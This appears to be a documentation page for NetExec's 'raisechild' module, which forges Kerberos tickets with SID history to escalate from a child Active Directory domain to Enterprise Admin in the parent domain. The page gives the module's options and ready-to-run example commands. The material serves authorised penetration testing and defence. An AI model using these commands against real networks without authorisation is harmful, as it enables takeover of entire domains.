# raisechild

`Admin-tier` · protocols: `ldap` · category: Privilege Escalation

Compromise parent domain from child domain via trust abuse

- **Phase:** `privilege-escalation`
- **Requires:** domain-admin-child
- **Produces:** tickets, hashes

## Opsec

Forges tickets using the trust key, with SID history of the parent domain's Enterprise Admins.

## Notes

Child-to-parent domain compromise through trust abuse (equivalent to Impacket raiseChild). Requires admin on the child domain.

## Module options

```text
Forge a Kerberos TGT using the child domain's krbtgt hash, with an extra SID targeting privileged groups in the parent domain.
Requires an existing trust with the parent.

USER        Target username to forge the ticket for (default: Administrator)
USER_ID     RID used as the user ID in the PAC (default: 500)
RID         RID used for the extra SID (default: 519 = Enterprise Admins)
ETYPE       Encryption type for the ticket: rc4, aes128, aes256 (default: aes256)

Examples:
netexec ldap <ip> -u <username> -p <password> -M raisechild -o USER=DC01$
netexec ldap <ip> -u <username> -p <password> -M raisechild -o USER_ID=1001
netexec ldap <ip> -u <username> -p <password> -M raisechild -o RID=512
netexec ldap <ip> -u <username> -p <password> -M raisechild -o ETYPE=aes256
```

## Example

```bash
nxc ldap <target> -u user -p pass -M raisechild
```

Source: `nxc/modules/raisechild.py` (576 lines)